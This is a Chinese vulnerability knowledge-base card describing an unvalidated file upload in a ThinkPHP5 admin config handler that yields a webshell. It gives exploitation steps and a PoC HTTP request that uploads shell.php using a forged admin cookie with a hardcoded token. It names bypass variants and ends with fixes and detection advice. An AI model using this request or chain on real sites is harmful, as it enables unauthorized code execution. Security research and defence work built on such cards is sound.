---
id: web-generic-file-upload-thinkphp5-admin-setup-editconf-no-extension-filter
title: ThinkPHP5 微盘后台 Setup::editconf 任意文件上传：pic_<id> 文件直接 move 到 public/uploads，无后缀校验 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: thinkphp5-admin-config-edit-file-move-uploads-no-extension-validation
tags:
- php
- thinkphp5
- file-upload
- webshell
- admin
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V985
  verified_at: '2026-11-21T01:14:33+08:00'
  notes: 已对照原文核对：Setup::editconf 先以 $this->otype != 3 拒绝，foreach POST 以 explode(_) 取 id、request()->file(pic_.id) 取文件、File::move(ROOT_PATH.public/uploads) 后把路径写回 config，ThinkPHP5 file() 仅包装 $_FILES 未做扩展名校验，与原文代码一致；截图07 multipart 中 pic_34 filename=os.php 内容 phpinfo 返回编辑成功，截图08访问 /public/uploads/20200907/...php 显示 PHP 7.1.9 phpinfo，证明 getshell。与 ThinkPHP get_image 无校验卡入口/字段映射不同（后者为未鉴权 trait），判 new。原文未标版本/CVE，affected_versions 为空。未在真实目标复测。
url: /docs/web/generic/file-upload/web-generic-file-upload-thinkphp5-admin-setup-editconf-no-extension-filter/
draft: false
kb_aliases:
- 微盘后台上传 getshell
- Setup editconf 任意文件上传
- ThinkPHP5 file move 无校验
- pic_ 文件字段上传
- 后台配置上传 Webshell
---

## 一句话结论

ThinkPHP5 微盘后台 `application/admin/controller/Setup.php` 的 `editconf()` 在 `otype==3`（管理员）后遍历全部 POST 字段，按 `字段名_<id>` 取出 id，并调用 `request()->file('pic_'.$id)` 取得上传文件，直接 `$file->move(ROOT_PATH.'public'.DS.'uploads')`：`file()`/`move()` 都没有扩展名白名单或内容校验，攻击者上传 `pic_1` 字段的 `.php` 文件即被原样保存到 Web 可访问的 `public/uploads/` 并回写进配置，访问即 getshell。管理员 Cookie 可通过本站硬编码 token 伪造（见关联卡），从而形成未授权到 RCE 的完整链。

## 原理

- **权限门槛仅为 otype**：`editconf()` 开头 `if($this->otype != 3){ echo '死你全家!'; exit; }`，而 `$this->otype` 来自客户端 Cookie（Base.php），并不是服务端会话角色——该门槛可被 Cookie 伪造绕过（见 `[[web-generic-auth-thinkphp5-denglu-cookie-hardcoded-md5-token-otype-forge]]`）。
- **字段到文件的映射**：`foreach ($data as $k => $v)` 遍历 POST；`$arr = explode('_',$k)`，`$_data['id'] = $arr[1]`；对每个配置项调用 `request()->file('pic_'.$_data['id'])`。因此提交配置字段（如 `x_1=...`）并附带文件字段 `pic_1`，即可让 id=1 的配置项处理该文件。
- **无校验的 move**：ThinkPHP5 的 `file()` 只是把 `$_FILES` 包装成 `File` 对象；`File::move($path)` 未传入 validate/rule 时按原文件名生成保存名并保留原始扩展名，没有扩展名白名单、MIME 校验或图片重编码。代码只检查 `if($file)` 与 `if($info)`。
- **落地位置可访问**：上传目录为 `ROOT_PATH.'public/uploads'`，路径写回 `$_data['value']` 并 `Db::name('config')->update($_data)`；Web 根通常指向 `public/`，所以 `/public/uploads/...`（或 `/uploads/...`）可被直接访问；服务器未禁止该目录执行 PHP 时，`.php` 文件即被执行。
- **利用前提**：需要管理员权限（`otype=3`），但本应用的该权限判定在 Cookie 中；即使不知道管理员口令，也可用 `denglu` Cookie 伪造进入后台后上传。上传成功还要求 `public/uploads` 存在且 Web 进程可写、PHP 可解析。

## 触发条件

- 目标为存在该 Setup 控制器的 ThinkPHP5 微盘应用，后台 `editconf` 路由可访问。
- 具备管理员会话或可伪造 `otype=3` 的 Cookie（Token 为硬编码 `md5('nimashabi')`）。
- `public/uploads` 目录存在/可创建且 Web 进程可写；Web 服务器允许该目录下 `.php` 被解析（默认常见配置即满足）。
- CSRF/上传频率等未额外拦截（后台表单通常带 ThinkPHP token，但伪造 Cookie 后可直接请求）。

## 利用步骤

1. 通过 Cookie 伪造或其它方式获得 `otype=3` 会话（见关联卡）。
2. 构造 multipart 请求到后台配置保存接口（如 `/admin/setup/editconf`）：
   - 普通配置字段名形如 `<任意名>_<id>`（用于让循环取到 id）；
   - 文件字段名 `pic_<id>`，文件名为 `shell.php`，内容为 PHP 代码。
3. 服务端 `request()->file('pic_1')->move(ROOT_PATH.'public/uploads')` 保存文件并保留 `.php` 后缀，路径写回配置。
4. 从响应/配置回显或按 ThinkPHP 保存规则（日期目录 + 文件名）拼接上传 URL，访问该 `.php` 验证执行。
5. 授权测试后用无害命令验证并清理上传文件与配置改动。

## PoC

multipart 请求示意（字段名按目标实际配置项调整，核心是 `pic_1`）：

```http
POST /admin/setup/editconf HTTP/1.1
Host: target
Cookie: think_var=zh-cn;denglu=think:{"otype":"3","userid":"1","token":"3c341b110c44ad9e7da4160e4f865b63"}
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="site_name_1"

test
------x
Content-Disposition: form-data; name="pic_1"; filename="shell.php"
Content-Type: application/octet-stream

<?php phpinfo(); ?>
------x--
```

服务端落盘关键代码：

```php
$file = request()->file('pic_'.$_data['id']);
$info = $file->move(ROOT_PATH . 'public' . DS . 'uploads');
$_data['value'] = '/public' . DS . 'uploads/' . $info->getSaveName();
```

说明：原文在源码环境确认上传文件被 move 到 `public/uploads`（截图 07/08）；未在真实目标执行。ThinkPHP5 默认保存名含日期子目录与原文件名/后缀，实际 URL 以响应或目录结构为准。

## 变体与关联

- **无管理员变体**：本卡的上传门槛是 `otype==3`；与 Cookie 伪造卡组合即为未授权链：`[[web-generic-auth-thinkphp5-denglu-cookie-hardcoded-md5-token-otype-forge]]`。
- **上传变体**：ThinkPHP5 `File::move()` 还可通过 `$file->validate(['ext'=>'jpg,png'])->move()` 做校验（本应用没有）；若目标加了扩展名白名单，可尝试图片马 + 解析配置、`.user.ini`/`.htaccess`（视服务器）等，参考 `[[web-generic-file-upload-htaccess-handler-override]]`、`[[web-php-file-inclusion-user-ini-auto-prepend-rce]]`。
- **同类卡**：`[[web-generic-file-upload-wordpress-wpdiscuz-wmuuploadfiles-mime-only-php]]`（同为大厂框架/插件上传只做单边校验）、`[[web-generic-file-upload-multi-suffix-php-htaccess-right-strip]]`（后缀绕过）。
- **其它利用**：该循环还会把任意 POST 字段写入 `config` 表（`Db::name('config')->update`），可篡改站点配置/模板等，配合模板编辑可形成其它 RCE 路径。

## 检测与防御

- **修复**：上传使用 `validate(['ext'=>'jpg,jpeg,png,gif','size'=>...])` 白名单并对图片重编码；保存名改用随机串+受控扩展名，禁止保留用户文件名后缀；上传目录禁止 PHP 执行。
- **权限**：后台鉴权改为服务端会话/随机 Token，`otype` 从数据库查询，不信任 Cookie 字段；后台操作加 CSRF token 校验。
- **检测**：`public/uploads/` 出现 `.php/.phtml` 等脚本文件；后台 `setup/editconf` 请求携带 `pic_*` 文件字段且 filename 为脚本后缀；配置表中 `value` 字段突变为 `/public/uploads/...php`；访问上传目录下新脚本文件的 200 响应。
- **加固**：Web 进程最小权限、上传目录独立存储/域名；文件完整性监控与 WebShell 扫描；WAF 拦截 multipart 中的脚本后缀与 `<?php` 内容。
